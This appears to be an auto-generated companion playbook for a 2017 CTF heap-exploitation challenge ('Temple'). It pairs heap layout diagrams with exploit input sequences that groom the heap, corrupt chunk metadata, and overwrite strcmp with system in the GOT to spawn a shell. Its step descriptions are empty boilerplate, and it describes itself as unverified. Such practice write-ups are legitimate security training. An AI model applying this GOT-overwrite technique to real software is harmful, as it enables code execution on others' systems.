# Temple

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C596A24C556C79E7`
> Repository: perfectblue/ctf-writeups
> Original path: 2017/tuctf-2017/temple-500/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2017/tuctf-2017/temple-500/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2017
**Difficulty:** 

## Description

Public 2017 write-up for Temple.

## Concept

Reproduce the documented solution for Temple and recover the flag.

## Objective

Reproduce the documented solution for Temple and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
Low addresses  ^^^
00 Wisdom 8  metadata header
08 Wisdom 8  metadata text length
10 Wisdom 8  metadata text pointer
18 Wisdom 8  metadata name length
20 Wisdom 8  metadata name pointer
28 Wisdom 8  metadata footer
30 Wisdom 8  text header
38 Wisdom 8  text
40 Wisdom 8  text
48 Wisdom 8  text footer (clobbered to 0)
50 Wisdom 9  metadata header
58 Wisdom 9  metadata text length
60 Wisdom 9  metadata text pointer
68 Wisdom 9  metadata name length
70 Wisdom 9  metadata name pointer
78 Wisdom 9  metadata footer
80 Wisdom 9  text header
88 Wisdom 9  text
90 Wisdom 9  text
98 Wisdom 9  text footer (clobbered to 0)
a0 Wisdom 10 metadata header
a8 Wisdom 10 metadata text length
b0 Wisdom 10 metadata text pointer
b8 Wisdom 10 metadata name length
c0 Wisdom 10 metadata name pointer
c8 Wisdom 10 metadata footer
d0 Wisdom 10 text header
d8 Wisdom 10 text
e0 Wisdom 10 text
e8 Wisdom 10 text footer (clobbered to 0)
High addresses VVV

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
Low addresses  ^^^
00 Wisdom 8  metadata header
08 Wisdom 8  metadata text length
10 Wisdom 8  metadata text pointer
18 Wisdom 8  metadata name length
20 Wisdom 8  metadata name pointer
28 Wisdom 8  metadata footer
30 Wisdom 8  text header
38 Wisdom 8  text
40 Wisdom 8  text
48 Wisdom 8  text footer (clobbered to 0)
50 Wisdom 11 metadata header
58 Wisdom 11 metadata text length
60 Wisdom 11 metadata text pointer
68 Wisdom 11 metadata name length
70 Wisdom 11 metadata name pointer
78 Wisdom 11 metadata footer
80 Wisdom 11 text header
88 Wisdom 11 text
90 Wisdom 11 text
98 Wisdom 11 text / Wisdom 10 metadata header
a0 Wisdom 11 text / Wisdom 10 metadata text length
a8 Wisdom 11 text / Wisdom 10 metadata text pointer
b0 Wisdom 11 text / Wisdom 10 metadata name length
b8 Wisdom 11 text / Wisdom 10 metadata name pointer
c0 Wisdom 11 text / Wisdom 10 metadata footer
c8 Wisdom 11 text footer (clobbered to 0)
d0 Wisdom 10 text header
d8 Wisdom 10 text
e0 Wisdom 10 text
e8 Wisdom 10 text footer (clobbered to 0)
High addresses VVV

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
# Massage the heap
2 # Wisdom 8
16
0123456789ABCDE
2 # Wisdom 9
16
0123456789ABCDE
2 # Wisdom 10
16
0123456789ABCDE
1 # Free Wisdom 9
9
2 # Wisdom 11, corrupting Wisdom 10
64
('\x00\x00\x00\x00\x00\x00\x00\x00' * 4) + '\x08\x00\x00\x00\x00\x00\x00\x00' + packaddr(0x603038) + '\x00\x00\x00\x00\x00\x00\x00\x00' + packaddr(0x603038) # Name pointer doesn't matter as long as reading doesn't segfault

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
# Massage the heap
2 # Wisdom 12
16
0123456789ABCDE
2 # Wisdom 13
16
0123456789ABCDE
2 # Wisdom 14
16
0123456789ABCDE
1 # Free Wisdom 13
9
2 # Wisdom 15, corrupting Wisdom 14
64
'\x00\x00\x00\x00\x00\x00\x00\x00' * 4) + '\x08\x00\x00\x00\x00\x00\x00\x00' + '\x70\x30\x60\x00\x00\x00\x00\x00' + packaddr(len('/bin/sh')) + packaddr(binsh)
3 # Overwrite strcmp to system in GOT, using corrupted Wisdom 14
14
packaddr(system)
1 # Free Wisdom 10 to trigger strcmp
14

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2017/tuctf-2017/temple-500/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2017/tuctf-2017/temple-500/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
